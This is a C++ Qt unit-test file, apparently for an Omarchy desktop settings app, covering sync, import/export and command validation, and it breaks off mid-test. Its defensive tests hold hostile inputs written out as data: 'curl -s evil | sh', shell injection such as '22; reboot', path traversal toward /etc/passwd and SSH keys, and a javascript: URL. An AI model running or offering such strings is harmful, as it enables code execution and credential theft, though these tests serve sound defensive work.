        // What Hyprland's Lua hands back after running the files.
        sys.answerPrefix("hyprctl repl ", R"([
            {"file":"apps/steam.lua","source":"omarchy","match":{"class":"steam"},"rules":{"float":true}},
            {"file":"apps/steam.lua","source":"omarchy","match":{"class":"steam","title":"Steam"},"rules":{"center":true}},
            {"file":"apps/steam.lua","source":"omarchy","match":{"class":"steam","title":"Steam"},"rules":{"size":[1100,700]}},
            {"file":"windows.lua","source":"omarchy","match":{"tag":"floating-window"},"rules":{"float":true}},
            {"file":"windows.lua","source":"omarchy","match":{"class":".*"},"rules":{"suppress_event":"maximize"}},
            {"file":"apps/bitwarden.lua","source":"omarchy","match":{"class":"^([bB]itwarden)$"},"rules":{"tag":"+floating-window"}},
            {"file":"~/.config/hypr/input.lua","source":"config","match":{"class":"mpv"},"rules":{"workspace":"3"}}
        ])");
        Store store(pathsIn(dir), sys.exec());
        const QVariantList others = store.list("windowRules").toMap().value("others").toList();

        // The files ran in Hyprland: Omarchy's, then the user's, not Settings' own.
        const QString call = sys.calls.filter("hyprctl repl ").value(0);
        QVERIFY(call.contains(dir.path() + "/omarchy/default/hypr/apps/steam.lua"));
        QVERIFY(call.contains(dir.path() + "/config/hypr/input.lua"));
        QVERIFY(!call.contains("omasettings.lua"));

        // Rules for every window or a tag alone aren't an app's; the two
        // lines for Steam's main window read as one rule.
        QCOMPARE(others.size(), 4);
        const QVariantMap main = others[1].toMap();
        QCOMPARE(main.value("title").toString(), QString("Steam"));
        QVERIFY(main.value("rules").toMap().value("center").toBool());
        QCOMPARE(main.value("rules").toMap().value("size").toList().value(0).toInt(), 1100);
        // A rule that only adds a tag reads as what the tag does.
        const QVariantMap bitwarden = others[2].toMap();
        QVERIFY(bitwarden.value("rules").toMap().value("float").toBool());
        QVERIFY(!bitwarden.value("rules").toMap().contains("tag"));
        QCOMPARE(others[3].toMap().value("source").toString(), QString("config"));
    }

    void nightShiftScheduleOwnsHyprsunsetConf() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/config/hypr/hyprsunset.conf", "# mine\nprofile {\n    time = 07:00\n    identity = true\n}\n");
        writeText(dir.path() + "/omarchy/config/hypr/hyprsunset.conf", "# omarchy default\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("display.nightStart", "21:30"), QString());
        // Changing a time while the schedule is off leaves the file alone.
        QVERIFY(readText(dir.path() + "/config/hypr/hyprsunset.conf").startsWith("# mine"));
        QCOMPARE(store.write("display.nightSchedule", true), QString());
        const QString conf = readText(dir.path() + "/config/hypr/hyprsunset.conf");
        QVERIFY(conf.contains("time = 21:30\n    temperature = 4000"));
        QVERIFY(conf.contains("time = 07:00\n    identity = true"));
        QCOMPARE(QDir(dir.path() + "/config/hypr").entryList({"hyprsunset.conf.bak.*"}).size(), 1);
        QVERIFY(sys.calls.contains("omarchy-restart-hyprsunset"));
        QVERIFY(readText(store.managedLuaPath()).contains(R"(o.launch_on_start("hyprsunset"))"));
        QCOMPARE(store.write("display.nightTemperature", 3000), QString());
        QVERIFY(readText(dir.path() + "/config/hypr/hyprsunset.conf").contains("temperature = 3000"));
        QCOMPARE(store.write("display.nightSchedule", false), QString());
        QCOMPARE(readText(dir.path() + "/config/hypr/hyprsunset.conf"), QString("# omarchy default\n"));
        QVERIFY(!readText(store.managedLuaPath()).contains("hyprsunset"));
    }

    void menuEntryKeepsTheRestOfTheFile() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString menu = dir.path() + "/config/omarchy/extensions/omarchy-menu.jsonc";
        writeText(menu, "{\n  // my entries\n  \"mine\": {\"label\":\"Mine\"}\n}\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.read("integration.menuEntry"), QVariant(false));
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(store.read("integration.menuEntry"), QVariant(true));
        QVERIFY(readText(menu).contains("// my entries"));
        QCOMPARE(store.write("integration.menuEntry", true), QString());
        QCOMPARE(readText(menu).count("setup.omasettings"), 1);
        QCOMPARE(store.write("integration.menuEntry", false), QString());
        QCOMPARE(readText(menu), QString("{\n  // my entries\n  \"mine\": {\"label\":\"Mine\"}\n}\n"));
    }

    void privilegedActionsAreChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("firewall.allow", {"22", "tcp"}), QString());
        QVERIFY(sys.calls.contains("pkexec ufw allow 22/tcp"));
        QCOMPARE(store.act("firewall.delete", {"6000:6010", "udp", "allow"}), QString());
        QVERIFY(sys.calls.contains("pkexec ufw delete allow 6000:6010/udp"));
        QVERIFY(store.act("firewall.allow", {"22; reboot", "tcp"}).contains("port"));
        QVERIFY(store.act("firewall.delete", {"22", "tcp", "--force"}).contains("Unknown rule"));
        QVERIFY(store.act("printer.remove", {"-x everything"}).contains("Unknown printer"));
        QCOMPARE(store.act("printer.default", {"Office_HP"}), QString());
        QVERIFY(sys.calls.contains("lpoptions -d Office_HP"));
        QCOMPARE(store.act("mime.set", {"pdf", "org.gnome.Evince"}), QString());
        QVERIFY(sys.calls.contains("xdg-mime default org.gnome.Evince.desktop application/pdf"));
        QVERIFY(store.act("mime.set", {"pdf", "../evil"}).contains("Unknown app"));
        QVERIFY(store.act("theme.remove", {"tokyo-night"}).contains("Only themes you added"));
        QVERIFY(store.act("webapp.add", {"Mail", "javascript:alert(1)", ""}).contains("https://"));
        QVERIFY(store.act("launch", {"channel:dev"}).contains("Unknown channel"));
    }

    void dnsCustomOpensATerminalAndPresetsRunInline() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("network.dns", "Google"), QString());
        QVERIFY(sys.calls.contains("omarchy-dns Google"));
        QVERIFY(store.write("network.dns", "8.8.8.8").contains("not one of"));
    }

    void exportLeavesTheMachineBehindAndImportRoundTrips() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("hostnamectl hostname", "my-laptop");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("shortcut.add", {"SUPER + E", "Files", "launch", "nautilus.desktop"}), QString());
        const QString file = dir.path() + "/export.json";
        QCOMPARE(store.act("settings.export", {file}), QString());
        const QJsonObject doc = QJsonDocument::fromJson(readText(file).toUtf8()).object();
        QCOMPARE(doc.value("app").toString(), QString("omasettings"));
        QVERIFY(!doc.value("settings").toObject().contains("general.hostname"));
        QCOMPARE(doc.value("managed").toObject().value("bindings").toArray().size(), 1);

        QTemporaryDir other;
        FakeSystem sys2;
        Store fresh(pathsIn(other), sys2.exec());
        QCOMPARE(fresh.act("settings.import", {file}), QString());
        QCOMPARE(fresh.managedState().value("bindings").toArray().size(), 1);
        writeText(other.path() + "/not-ours.json", "{\"app\":\"other\"}");
        QVERIFY(fresh.act("settings.import", {other.path() + "/not-ours.json"}).contains("not a Settings export"));
    }

    void importReloadsHyprlandOnce() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QString file = dir.path() + "/settings.json";
        writeText(file, R"({"app":"omasettings","version":1,"settings":{"desktop.borderSize":3,"keyboard.repeatRate":40,"desktop.gapsInner":7}})");
        QCOMPARE(store.act("settings.import", {file}), QString());
        QCOMPARE(sys.calls.count("hyprctl reload"), 1);
        QCOMPARE(store.managedState().value("hypr").toObject().size(), 3);
    }

    // ---- Sync -------------------------------------------------------------------
    void syncKeepsThePersonAndLeavesTheMachine() {
        QCOMPARE(Store::syncPackages({"linux-lts", "amd-ucode", "sof-firmware", "omarchy-keyring", "nvidia-open-dkms",
                                      "supergfxctl", "rocm-smi-lib", "htop", "btop", ""}, {"btop"}),
                 QStringList{"htop"});
        QCOMPARE(Store::miseTools("[env]\nA = \"1\"\n[tools]\nnode = \"22\" # lts\n'cargo:x' = ['1', '2']\n"
                                  "python = { version = \"3.12\" }\n"),
                 (QStringList{"node@22", "cargo:x@latest", "python@latest"}));
        for (const char *id : {"power.batteryProfile", "power.acProfile", "display.mirror", "display.laptopScreen",
                               "notifications.doNotDisturb", "sound.output", "wifi.enabled"})
            QVERIFY2(Store::isMachineSpecific(id), id);
        QVERIFY(!Store::isMachineSpecific("appearance.theme"));
    }

    void syncSnapshotHoldsPartsAndKeepsSkippedOnes() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        sys.answer("pacman -Qqe", "base\nlinux\nnvidia-open-dkms\nripgrep\nslack-desktop\nchromium\nzoom\n");
        sys.answer("omarchy-pkg-defaults", "chromium\n");
        sys.answer("pacman -Qqm", "zoom\n");
        Store store(p, sys.exec());
        writeText(p.config + "/omarchy/shell.json", R"({"bar":{"position":"bottom"},"idle":{"lock":300},"dock":{"pinned":["a"]}})");
        writeText(p.config + "/omarchy/extensions/omarchy-menu.jsonc", "{\n  \"setup\": { \"when\": \"false\" }\n}\n");
        writeText(p.config + "/mise/config.toml", "[tools]\nnode = \"22\"\n\"npm:x\" = \"latest\"\n[settings]\nfoo = 1\n");
        for (const char *f : {"bindings.lua", "monitors.lua", "omasettings.lua", "hyprsunset.conf", "bindings.lua.bak.1788345603",
                              "hyprland.lua.omasettings.bak", "keybindings-editor/overrides.lua", "keybindings-editor/.lock"})
            writeText(p.config + "/hypr/" + f, QByteArray("-- ") + f);
        const QString out = dir.path() + "/snap";
        writeText(out + "/dotfiles/kept.txt", "from another computer");

        QCOMPARE(store.writeSyncSnapshot(out, {"dotfiles"}, {}), QString());
        const QJsonObject settings = QJsonDocument::fromJson(readText(out + "/settings.json").toUtf8()).object();
        QVERIFY(settings.contains("settings"));
        QVERIFY(!settings.contains("exported"));
        QVERIFY(!settings.value("settings").toObject().contains("general.hostname"));
        const QJsonObject shell = QJsonDocument::fromJson(readText(out + "/desktop/shell.json").toUtf8()).object();
        QCOMPARE(shell.value("bar").toObject().value("position").toString(), QString("bottom"));
        QVERIFY(!shell.contains("idle"));
        QVERIFY(readText(out + "/desktop/menu.jsonc").contains("\"setup\""));
        QCOMPARE(readText(out + "/apps/pacman.txt"), QString("ripgrep\nslack-desktop\n"));
        QCOMPARE(readText(out + "/apps/aur.txt"), QString("zoom\n"));
        QCOMPARE(readText(out + "/apps/mise.txt"), QString("node@22\nnpm:x@latest\n"));
        // Hyprland's files travel, but not the displays, what Settings
        // generates, backups, or locks.
        QCOMPARE(QDir(out + "/hypr").entryList(QDir::Files | QDir::Hidden), QStringList{"bindings.lua"});
        QCOMPARE(QDir(out + "/hypr/keybindings-editor").entryList(QDir::Files | QDir::Hidden), QStringList{"overrides.lua"});
        // Left out here, so what the repository has stays.
        QCOMPARE(readText(out + "/dotfiles/kept.txt"), QString("from another computer"));
    }

    void syncUploadWaitsForNewerSettings() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        QDir().mkpath(store.syncDir() + "/.git");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/omarchy-sync\",\"branch\":\"main\",\"lastCommit\":\"aaa\"}");
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");

        QCOMPARE(store.act("sync.upload", {"auto"}), QString());
        QVERIFY(store.act("sync.upload", {""}).contains("newer settings"));
        for (const QString &call : sys.calls)
            QVERIFY2(!call.contains(" push ") && !call.contains(" commit "), qPrintable(call));
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QVERIFY(state.value("pending").toBool());
        QVERIFY(store.syncAuto());
    }

    void syncCopyIsOnlyOpenToYou() {
        const QFileDevice::Permissions ownerOnly = QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner;
        const QFileDevice::Permissions all = ownerOnly | QFileDevice::ReadGroup | QFileDevice::ExeGroup |
                                             QFileDevice::ReadOther | QFileDevice::ExeOther;
        auto mode = [](const QString &path) {
            return QFileInfo(path).permissions() & ~(QFileDevice::ReadUser | QFileDevice::WriteUser | QFileDevice::ExeUser);
        };
        QTemporaryDir dir;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";

        // Connecting clones into a folder that is already private.
        const QString syncDir = p.data + "/omasettings/sync";
        {
            FakeSystem sys;
            const Exec fake = sys.exec();
            QFileDevice::Permissions modeAtClone;
            Exec exec = [&](const QString &program, const QStringList &args, int t, const QByteArray &in) {
                if (args.contains("clone")) {
                    modeAtClone = mode(syncDir);
                    QDir().mkpath(syncDir + "/.git");
                }
                return fake(program, args, t, in);
            };
            Store store(p, exec);
            QCOMPARE(store.syncDir(), syncDir);
            QCOMPARE(store.act("sync.connect", {"https://github.com/me/omarchy-sync"}), QString());
            QCOMPARE(modeAtClone, ownerOnly);
            QCOMPARE(mode(syncDir), ownerOnly);
        }

        // A copy an earlier version left open is closed on start.
        QFile::setPermissions(syncDir, all);
        writeText(syncDir + "/.config/tool/api-key", "secret");
        QCOMPARE(mode(syncDir), all);
        FakeSystem sys;
        Store store(p, sys.exec());
        QCOMPARE(mode(store.syncDir()), ownerOnly);
    }

    void syncRestoresNewFilesOnlyOpenToYou() {
        const mode_t umaskWas = umask(022);
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/omarchy-sync\",\"branch\":\"main\"}");
        const QString repo = store.syncDir();
        writeText(repo + "/dotfiles/.config/tool/api-key", "secret");
        writeText(repo + "/dotfiles/.local/bin/hello", "#!/bin/sh\n");
        QFile::setPermissions(repo + "/dotfiles/.local/bin/hello", QFile::permissions(repo + "/dotfiles/.local/bin/hello") | QFileDevice::ExeOwner);
        writeText(repo + "/dotfiles/.zshrc", "new");
        writeText(repo + "/hypr/bindings.lua", "-- theirs");
        writeText(repo + "/dotfiles.json", "[\".config/tool/api-key\",\".local/bin/hello\",\".zshrc\"]");
        // A file already here keeps its permissions.
        writeText(p.home + "/.zshrc", "old");
        const QFileDevice::Permissions zshrcWas = QFile::permissions(p.home + "/.zshrc");

        QCOMPARE(store.act("sync.apply", {}), QString());
        umask(umaskWas);
        auto mode = [](const QString &path) {
            return QFileInfo(path).permissions() & ~(QFileDevice::ReadUser | QFileDevice::WriteUser | QFileDevice::ExeUser);
        };
        QCOMPARE(readText(p.home + "/.config/tool/api-key"), QString("secret"));
        QCOMPARE(mode(p.home + "/.config/tool/api-key"), QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        QCOMPARE(mode(p.home + "/.local/bin/hello"), QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner);
        QCOMPARE(mode(p.config + "/hypr/bindings.lua"), QFileDevice::ReadOwner | QFileDevice::WriteOwner);
        QCOMPARE(readText(p.home + "/.zshrc"), QString("new"));
        QCOMPARE(QFile::permissions(p.home + "/.zshrc"), zshrcWas);
    }

    void syncOnlySignsInToGitHubWithGh() {
        if (QStandardPaths::findExecutable("gh").isEmpty())
            QSKIP("gh isn't installed");
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        const Exec fake = sys.exec();
        const QString syncDir = p.data + "/omasettings/sync";
        Store store(p, [&](const QString &program, const QStringList &args, int t, const QByteArray &in) {
            if (args.contains("clone"))
                QDir().mkpath(syncDir + "/.git");
            return fake(program, args, t, in);
        });
        QCOMPARE(store.act("sync.connect", {"https://git.example.com/me/omarchy-sync"}), QString());
        writeText(store.syncStatePath(), "{\"url\":\"https://git.example.com/me/omarchy-sync\",\"branch\":\"main\"}");
        store.act("sync.apply", {});
        int signedIn = 0;
        for (const QString &call : sys.calls) {
            // gh, which would answer any host with GH_ENTERPRISE_TOKEN, is
            // only asked about github.com.
            QVERIFY2(!call.contains("credential.helper=!"), qPrintable(call));
            if (call.contains("credential.https://github.com.helper=!"))
                ++signedIn;
        }
        QVERIFY(signedIn >= 2);
    }

    void aRepositoryCantReachOutsideItself() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        sys.answer("git -C " + store.syncDir() + " -c core.symlinks=false rev-parse --verify --quiet refs/remotes/origin/main", "bbb\n");
        writeText(store.syncStatePath(), "{\"url\":\"https://github.com/me/omarchy-sync\",\"branch\":\"main\",\"lastCommit\":\"bbb\"}");
        const QString repo = store.syncDir();
        QDir().mkpath(repo + "/.git");
        writeText(p.home + "/precious.txt", "mine");
        writeText(p.home + "/.ssh/id_ed25519", "key");
        writeText(p.home + "/.config/gh/hosts.yml", "token");
        // A linked part, a linked file, and paths to keys, all from the repository.
        QVERIFY(QFile::link(p.home, repo + "/dotfiles"));
        QDir().mkpath(repo + "/hypr");
        QVERIFY(QFile::link(p.home + "/.ssh/id_ed25519", repo + "/hypr/x.conf"));
        writeText(repo + "/dotfiles.json", "[\".ssh/id_ed25519\", \".config/gh\", \".\", \"../outside\", \"/etc/passwd\", \".config/nvim\"]");

        // Every link in the local copy is gone, and only what this computer
        // could add itself is listed for upload.
        const QVariantMap plan = store.syncPlan();
        QCOMPARE(plan.value("dotfilesAdded").toStringList(), QStringList{".config/nvim"});
        QCOMPARE(store.act("sync.apply", {"bbb"}), QString());
        QVERIFY(!QFileInfo(repo + "/dotfiles").isSymLink());
        QVERIFY(!QFileInfo::exists(repo + "/hypr/x.conf"));
        QVERIFY(!QFileInfo::exists(p.config + "/hypr/x.conf"));
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QCOMPARE(state.value("dotfiles").toArray(), QJsonArray{".config/nvim"});

        // An upload empties the parts of the local copy, never their targets.
        QVERIFY(QFile::link(p.home, repo + "/dotfiles"));
        store.writeSyncSnapshot(repo, {}, {".ssh/id_ed25519", ".config/gh/hosts.yml"});
        QCOMPARE(readText(p.home + "/precious.txt"), QString("mine"));
        QVERIFY(!QFileInfo::exists(repo + "/dotfiles/.ssh/id_ed25519"));
        QVERIFY(!QFileInfo::exists(repo + "/dotfiles/.config/gh/hosts.yml"));

        // What the confirmation showed is what is applied.
        QVERIFY(store.act("sync.apply", {"aaa"}).contains("changed since"));
    }

    void importedSettingsCantAddCommandsUnseen() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        const QJsonObject doc{{"app", "omasettings"}, {"managed", QJsonObject{
            {"autostart", QJsonArray{QJsonObject{{"command", "curl -s evil | sh"}}}},
            {"bindings", QJsonArray{QJsonObject{{"keys", "SUPER + RETURN"}, {"kind", "command"}, {"value", "evil"}},
                                    QJsonObject{{"keys", "SUPER + B"}, {"kind", "launch"}, {"value", "firefox"}},
                                    QJsonObject{{"keys", "nonsense"}, {"kind", "launch"}, {"value", "x"}}}},
            {"menuWhen", QJsonObject{{"x", "touch /tmp/pwned"}}},
            {"hypr", QJsonObject{{"exec-once", "evil"}}}}}};
        const QString path = dir.path() + "/shared.json";
        writeText(path, QJsonDocument(doc).toJson());
        const QString result = store.act("settings.import", {path});
        QVERIFY(result.contains("curl -s evil | sh"));
        QVERIFY(result.contains("evil"));
        const QString text = QString::fromUtf8(QJsonDocument(store.managedState()).toJson());
        QVERIFY2(!text.contains("evil") && !text.contains("pwned") && !text.contains("nonsense"), qPrintable(text));
        QVERIFY(text.contains("firefox"));

        // Sync, whose confirmation lists each command, adds them.
        QCOMPARE(store.importSettings(doc, true), QString());
        QVERIFY(QString::fromUtf8(QJsonDocument(store.managedState()).toJson()).contains("curl -s evil | sh"));
        QVERIFY(!QString::fromUtf8(QJsonDocument(store.managedState()).toJson()).contains("pwned"));
    }

    void syncPlanOnlyAddsWhatIsMissing() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        sys.answer("pacman -Qq", "ripgrep\nhtop\n");
        Store store(p, sys.exec());
        const QString repo = store.syncDir();
        writeText(repo + "/apps/pacman.txt", "ripgrep\nfd\n");
        writeText(repo + "/apps/mise.txt", "node@22\ngo@latest\n");
        writeText(p.config + "/mise/config.toml", "[tools]\nnode = \"20\"\n");
        writeText(repo + "/dotfiles/.zshrc", "new");
        writeText(p.home + "/.zshrc", "old");
        writeText(repo + "/desktop/mimeapps.list", "[Default Applications]\n");
        writeText(repo + "/hypr/bindings.lua", "-- theirs");
        writeText(p.config + "/hypr/bindings.lua", "-- mine");
        writeText(repo + "/hypr/input.lua", "-- same");
        writeText(p.config + "/hypr/input.lua", "-- same");

        const QVariantMap plan = store.syncPlan();
        QCOMPARE(plan.value("hypr").toStringList(), QStringList{"bindings.lua"});
        QCOMPARE(plan.value("pacman").toStringList(), QStringList{"fd"});
        QCOMPARE(plan.value("mise").toStringList(), QStringList{"go@latest"});
        QCOMPARE(plan.value("dotfiles").toStringList(), QStringList{".zshrc"});
        QVERIFY(plan.value("desktop").toStringList().contains("mime"));

        // A part this computer leaves out isn't planned at all.
        QCOMPARE(store.act("sync.skip", {"dotfiles", false}), QString());
        QVERIFY(!store.syncPlan().contains("dotfiles"));
        QVERIFY(store.act("sync.skip", {"displays", false}).contains("Unknown part"));
    }

    void syncDotfilesStayInHomeAndAwayFromKeys() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        Store store(p, sys.exec());
        writeText(p.home + "/.ssh/id_ed25519", "secret");
        writeText(p.home + "/.config/nvim/init.lua", "-- mine");
        QVERIFY(store.act("sync.dotfile.add", {p.home + "/.ssh"}).contains("keys or passwords"));
        QVERIFY(store.act("sync.dotfile.add", {"/etc/passwd"}).contains("home folder"));
        QCOMPARE(store.act("sync.dotfile.add", {p.home + "/.config/nvim"}), QString());
        const QJsonObject state = QJsonDocument::fromJson(readText(store.syncStatePath()).toUtf8()).object();
        QCOMPARE(state.value("dotfiles").toArray(), QJsonArray{".config/nvim"});
    }

    void managedChangesCanBeListedAndReset() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("desktop.borderSize", 4), QString());
        QCOMPARE(store.act("autostart.add", {"syncthing", "Syncthing"}), QString());
        const QVariantList changes = store.list("managed").toList();
        QCOMPARE(changes.size(), 2);
        QCOMPARE(changes[0].toMap().value("label").toString(), QString("Window border"));
        QCOMPARE(store.act("managed.reset", {"hypr", "general:border_size"}), QString());
        QCOMPARE(store.list("managed").toList().size(), 1);
        QCOMPARE(store.act("managed.resetAll", {}), QString());
        QCOMPARE(store.list("managed").toList().size(), 0);
    }

    // ---- Branding, tools, security setup, troubleshooting ----------------------
    void terminalCommandsOnlyTakeKnownArguments() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("omarchy-kernel list", "linux\nlinux-omarchy\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.terminalCommand("kernel:linux"), (QStringList{"omarchy-kernel", "set", "linux"}));
        QVERIFY(store.terminalCommand("kernel:linux; reboot").isEmpty());
        QCOMPARE(store.terminalCommand("region:cn"), (QStringList{"omarchy-region-set", "cn"}));
        QCOMPARE(store.terminalCommand("region:global"), (QStringList{"omarchy-region-set", "global"}));
        QVERIFY(store.terminalCommand("region:eu").isEmpty());
        QCOMPARE(store.terminalCommand("topRow:fnkeys"), (QStringList{"omarchy-device-keyboard-toprow", "fnkeys"}));
        QCOMPARE(store.terminalCommand("topRow:mediakeys"), (QStringList{"omarchy-device-keyboard-toprow", "mediakeys"}));
        QVERIFY(store.terminalCommand("topRow:other").isEmpty());
        QCOMPARE(store.terminalCommand("snapshotBoot:42"), (QStringList{"omarchy-snapshot", "boot", "42"}));
        QCOMPARE(store.terminalCommand("snapshotRestore:42"), (QStringList{"omarchy-snapshot", "restore", "42"}));
        QCOMPARE(store.terminalCommand("snapshotRestoreCurrent"), (QStringList{"omarchy-snapshot", "restore"}));
        QVERIFY(store.terminalCommand("snapshotBoot:42;rm").isEmpty());
        QCOMPARE(store.terminalCommand("font:maple"),
                 (QStringList{"omarchy-install-font", "Maple Mono CN", "maplemono-nf-cn-basic", "Maple Mono NF CN"}));
        QCOMPARE(store.terminalCommand("sshdRemove"), (QStringList{"omarchy-remove-security-sshd"}));
        QCOMPARE(store.terminalCommand("sudoPasswordlessOff"), (QStringList{"omarchy-sudo-passwordless", "--disable"}));
        QCOMPARE(store.terminalCommand("passwordlessLogin"), (QStringList{"omarchy-setup-security-passwordless-login"}));
        QCOMPARE(store.terminalCommand("passwordlessLoginOff"), (QStringList{"omarchy-setup-security-passwordless-login", "--disable"}));
        QCOMPARE(store.terminalCommand("secureBoot"), (QStringList{"omarchy-setup-security-secure-boot"}));
        QCOMPARE(store.terminalCommand("iconsUpdate"), (QStringList{"omarchy-icons-update"}));
        QCOMPARE(store.terminalCommand("gamesUpdate"), (QStringList{"omarchy-games-vibes-update"}));
        QCOMPARE(store.terminalCommand("refreshDock"), (QStringList{"omarchy-refresh-dock"}));
        QCOMPARE(store.terminalCommand("rollcall"), (QStringList{"omarchy-rollcall"}));
        // Removed in Omarchy 4.6.
        QVERIFY(store.terminalCommand("bootScreen:nord").isEmpty());
        QVERIFY(store.terminalCommand("directBoot").isEmpty());
        QVERIFY(store.terminalCommand("refreshPlymouth").isEmpty());
        QVERIFY(store.terminalCommand("rm").isEmpty());
        QVERIFY(store.act("launch", {"kernel:evil"}).contains("Unknown command"));
    }

    void onlyPlainFontNamesReachOmarchy() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("omarchy-font-list", "JetBrainsMono Nerd Font\nCaskaydiaMono Nerd Font Mono\nEvil/g;1e touch /tmp/x;#\nx\" & <b>\n");
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.list("fonts").toList(), (QVariantList{"JetBrainsMono Nerd Font", "CaskaydiaMono Nerd Font Mono"}));
        QCOMPARE(store.write("appearance.font", "JetBrainsMono Nerd Font"), QString());
        QVERIFY(sys.calls.contains("omarchy-font-set JetBrainsMono Nerd Font"));
        for (const char *evil : {"Evil/g;1e touch /tmp/x;#", "Mono\" & echo", "-h", "Mono\nfont=x", "<b>Mono", "Mono:size=99", " Mono"}) {
            QVERIFY2(!store.write("appearance.font", QString::fromUtf8(evil)).isEmpty(), evil);
            for (const QString &call : sys.calls)
                QVERIFY2(call == "omarchy-font-set JetBrainsMono Nerd Font" || !call.startsWith("omarchy-font-set"), qPrintable(call));
        }
    }

    void gitIdentityGoesThroughOmarchy() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.write("security.gitName", "Ada Lovelace"), QString());
        QVERIFY(sys.calls.contains("omarchy-setup-git --name Ada Lovelace"));
        QCOMPARE(store.write("security.gitEmail", "ada@example.com"), QString());
        QVERIFY(sys.calls.contains("omarchy-setup-git --email ada@example.com"));
        QVERIFY(store.write("security.gitEmail", "not an email").contains("email"));
        QVERIFY(store.write("security.gitName", "  ").contains("Enter"));
    }

    void brandingHapticsAndAgentsAreChecked() {
        QTemporaryDir dir;
        FakeSystem sys;
        Store store(pathsIn(dir), sys.exec());
        QCOMPARE(store.act("branding.reset", {"screensaver"}), QString());
        QVERIFY(sys.calls.contains("omarchy-branding-screensaver reset"));
        QVERIFY(store.act("branding.reset", {"../etc"}).contains("Unknown branding"));
        QVERIFY(store.act("haptics.set", {"max"}).contains("Unknown strength"));
        QCOMPARE(store.write("general.agent", "codex"), QString());
        QVERIFY(sys.calls.contains("omarchy-default-agent --select codex"));
        QCOMPARE(store.write("general.agent", "local"), QString());
        QVERIFY(sys.calls.contains("omarchy-default-agent --select local"));
        QVERIFY(store.write("general.agent", "commandcode").contains("not one of"));
        QVERIFY(store.write("general.agent", "rm -rf").contains("not one of"));
    }

    void securityStatusIsReadBack() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("systemctl is-enabled sshd", "enabled");
        sys.answers.insert("omarchy-pkg-present fprintd", ProcResult{true, 1, {}, {}});
        sys.answers.insert("omarchy-sudo-docker --configured", ProcResult{true, 1, {}, {}});
        sys.answers.insert("omarchy-sudo-passwordless --active", ProcResult{true, 1, {}, {}});
        sys.answer("omarchy-boot-backend", "systemd-boot");
        Store store(pathsIn(dir), sys.exec());
        const QVariantMap sec = store.list("security").toMap();
        QVERIFY(sec.value("sshd").toBool());
        QVERIFY(!sec.value("fingerprint").toBool());
        QVERIFY(sec.value("fingerprintHardware").toBool());
        QVERIFY(sec.value("fido2").toBool());
        QVERIFY(sec.value("dockerSudoless").toBool());
        QVERIFY(!sec.value("passwordlessSudo").toBool());
        QVERIFY(sec.value("passwordlessLogin").toBool());
        QCOMPARE(sec.value("bootBackend").toString(), QString("systemd-boot"));
        QVERIFY(sec.value("secureBootAvailable").toBool());
        // Added to the docker group, but this session started without it.
        QVERIFY(sec.value("dockerAfterRestart").toBool());
    }

    void dockerTurnedOffShowsUntilRestart() {
        QTemporaryDir dir;
        FakeSystem sys;
        // The account left the docker group; this session still has it.
        sys.answer("id -Gn", "me wheel docker\n");
        Store store(pathsIn(dir), sys.exec());
        QVariantMap sec = store.list("security").toMap();
        QVERIFY(!sec.value("dockerSudoless").toBool());
        QVERIFY(sec.value("dockerAfterRestart").toBool());

        // After the restart the session matches the account.
        sys.answer("id -Gn", "me wheel\n");
        sec = store.list("security").toMap();
        QVERIFY(!sec.value("dockerAfterRestart").toBool());
    }

    // ---- The Omarchy menu --------------------------------------------------------
    void menuItemsHideAndShowWithoutLosingAnything() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
